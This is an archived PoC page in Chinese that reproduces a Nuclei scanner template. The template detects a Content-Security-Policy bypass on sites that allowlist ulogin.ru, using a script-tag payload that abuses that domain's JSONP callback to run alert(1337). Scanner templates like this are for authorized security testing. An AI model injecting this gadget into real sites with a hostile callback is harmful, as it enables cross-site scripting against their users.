---
title: 'ulogin-csp-bypass: Content-Security-Policy Bypass - ULogin'
cve: ''
severity: 中危
type: ''
vendor: ''
product: ULogin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ulogin-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/sj5ZzINECUtyFsGGnQ00woUybdtumDDdIomy0yuBeXyu6AluQM3vE8lSPFdMDqQBkJPDQknMnz-5qzUmDM9KyhfcMaIx6nKh1liQhk0
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
---

# ulogin-csp-bypass: Content-Security-Policy Bypass - ULogin

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sj5ZzINECUtyFsGGnQ00woUybdtumDDdIomy0yuBeXyu6AluQM3vE8lSPFdMDqQBkJPDQknMnz-5qzUmDM9KyhfcMaIx6nKh1liQhk0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：ULogin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ulogin-csp-bypass

info:
  name: Content-Security-Policy Bypass - ULogin
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,ulogin,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "ulogin.ru"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: ulogin_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://ulogin.ru/token.php?callback=alert(1337)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "ulogin_csp_xss == true"
# digest: 4a0a00473045022100bb031fcb6082919d85f2ec32bdb45dcc3159ea7e0d1d67db800df7cc87accfa2022054b787971b3a242ae6a0562e76dc68aaa8cd611d50767ee54cbd6028cc3819ce:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ulogin-csp-bypass-content-security-policy-bypass-ulogin.yaml`](../../pocs/2025/2025_ulogin-csp-bypass-content-security-policy-bypass-ulogin.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ulogin-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
